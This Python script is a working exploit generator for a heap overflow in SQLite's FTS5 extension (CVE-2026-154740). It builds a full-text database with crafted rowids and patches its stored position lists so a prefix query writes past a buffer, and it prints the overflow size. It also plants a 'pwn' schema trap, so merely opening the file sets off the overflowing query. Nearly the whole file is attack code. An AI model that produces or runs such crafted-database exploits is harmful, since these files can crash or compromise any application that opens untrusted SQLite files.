#!/usr/bin/env python3
"""CVE-2026-154740 small-capacity overflow generator (SQLite 3.54.0).

Builds an FTS5 database whose prefix query 'a*' merges two terms ('aa','ab')
on shared rows, with 1-byte corrupt position lists [0x01] (trailing column
marker).  Each corrupt list makes sqlite3Fts5PoslistNext64() read the next
doclist entry header (rowid delta varint -> column, size varint -> offset+2)
as a ghost position.  Positions are re-encoded in tmp, and the merged row
borrows the next entry's header bytes, so the output grows by ~6 bytes per
shared row while the global budget only reserves 9 + 10*nBuf = 159 bytes.

Rowid layout (D = A + B):
  S_i = i*D            shared   'aa ab'  -> terms aa (delta to next = A), ab (delta to next = D)
  F_i = S_i + A        filler   'aa'     -> term aa only (delta A to F, then B to next S)
  T   = (R+1)*D        sentinel 'ab'     -> term ab only, so the last shared ab list has a successor

A=0x7FFFFF00 (5-byte FTS5 varint, < 2^31 so ghost columns stay positive),
B=1 (1-byte varint), D=0x7FFFFF01 (5-byte).  Measured formulas (see RAPPORT):
  input doclist bytes  = 17*R + 11
  nOut                 = 17*R + 170      (input + 9 + 10*15)
  out.n final          = 23*R + 7
  capacity nSpace      = next power of two >= nOut
  overflow             = 23*R + 7 - nSpace
"""
import argparse, os, sqlite3, subprocess, sys

A = 0x7FFFFF00
B = 1
D = A + B

def rdvar(b, i):
    v = 0; n = 0
    while True:
        c = b[i + n]; n += 1
        if n <= 8:
            v = (v << 7) | (c & 0x7f)
        else:
            v = (v << 8) | c
        if not (c & 0x80):
            break
        if n >= 9:
            break
    return v, n

def parse_leaf(b):
    nn = len(b)
    fro = (b[0] << 8) | b[1]
    sz = (b[2] << 8) | b[3]
    i = sz; offs = []; cur = 0
    while i < nn:
        v, n = rdvar(b, i); i += n; cur += v; offs.append(cur)
    terms = []
    prev = b''
    for ti, off in enumerate(offs):
        i = off
        if ti == 0:
            nNew, n = rdvar(b, i); i += n; term = b[i:i+nNew]; i += nNew
        else:
            nKeep, n = rdvar(b, i); i += n; nNew, n = rdvar(b, i); i += n
            term = prev[:nKeep] + b[i:i+nNew]; i += nNew
        prev = term
        end = offs[ti + 1] if ti + 1 < len(offs) else sz
        entries = []
        while i < end:
            d, n = rdvar(b, i); i += n
            s, n = rdvar(b, i); i += n
            npos = s >> 1
            entries.append((i, npos))
            i += npos
        terms.append((term, entries))
    return fro, sz, offs, terms

def make_db(path, R, sqlite_cli, pgsz=65536):
    if os.path.exists(path):
        os.remove(path)
    sql = ["CREATE VIRTUAL TABLE ft USING fts5(c0, content='');",
           "INSERT INTO ft(ft,rank) VALUES('pgsz', %d);" % pgsz, "BEGIN;"]
    items = []
    for i in range(1, R + 1):
        s = i * D
        items.append((s, 'aa ab'))
        items.append((s + A, 'aa'))
    items.append(((R + 1) * D, 'ab'))   # T2-only sentinel
    for rid, txt in sorted(items):
        sql.append("INSERT INTO ft(rowid,c0) VALUES(%d,'%s');" % (rid, txt))
    sql.append("COMMIT;")
    p = subprocess.run([sqlite_cli, path], input="\n".join(sql) + "\n",
                       text=True, capture_output=True)
    if p.returncode != 0:
        sys.exit("sqlite3 failed: %s\n%s" % (p.stderr, p.stdout))

def corrupt(path):
    con = sqlite3.connect(path)
    rows = list(con.execute("SELECT id, block FROM ft_data WHERE id > 16 ORDER BY id"))
    npatched = 0
    for id_, b in rows:
        b = bytearray(b)
        fro, sz, offs, terms = parse_leaf(bytes(b))
        for term, entries in terms:
            if term not in (b'0aa', b'0ab'):
                print("  term %r ignored (%d entries)" % (term, len(entries)))
                continue
            for poff, npos in entries:
                if npos == 1:
                    b[poff] = 0x01
                    npatched += 1
        con.execute("UPDATE ft_data SET block=? WHERE id=?", (bytes(b), id_))
    con.commit(); con.close()
    return npatched

def add_trap(path, sqlite_cli, query="a*"):
    trap = (".dbconfig defensive off\nCREATE VIEW pwn AS SELECT 1 AS z;\n"
            "PRAGMA writable_schema=ON;\n"
            "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,"
            "'CREATE TABLE IF NOT EXISTS pwn AS SELECT count(*) FROM ft(''%s'')');\n" % query)
    p = subprocess.run([sqlite_cli, path], input=trap, text=True, capture_output=True)
    if p.returncode != 0:
        sys.exit("trap failed: %s\n%s" % (p.stderr, p.stdout))

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("R", type=int)
    ap.add_argument("out", nargs="?", default=None)
    ap.add_argument("--sqlite", default="sqlite3")
    ap.add_argument("--no-trap", action="store_true")
    a = ap.parse_args()
    out = a.out or ("small_r%d.db" % a.R)
    make_db(out, a.R, a.sqlite)
    npatch = corrupt(out)
    if not a.no_trap:
        add_trap(out, a.sqlite)
    nout = 17 * a.R + 170
    nspace = 1
    while nspace < nout:
        nspace *= 2
    final = 23 * a.R + 7
    print("built %s R=%d patched=%d nOut=%d nSpace=%d final=%d overflow=%d"
          % (out, a.R, npatch, nout, nspace, final, final - nspace))

if __name__ == "__main__":
    main()
